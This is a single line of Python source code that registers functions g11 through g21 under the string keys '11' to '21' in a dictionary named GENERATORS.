GENERATORS.update({"11": g11, "12": g12, "13": g13, "14": g14, "15": g15, "16": g16, "17": g17, "18": g18, "19": g19, "20": g20, "21": g21})
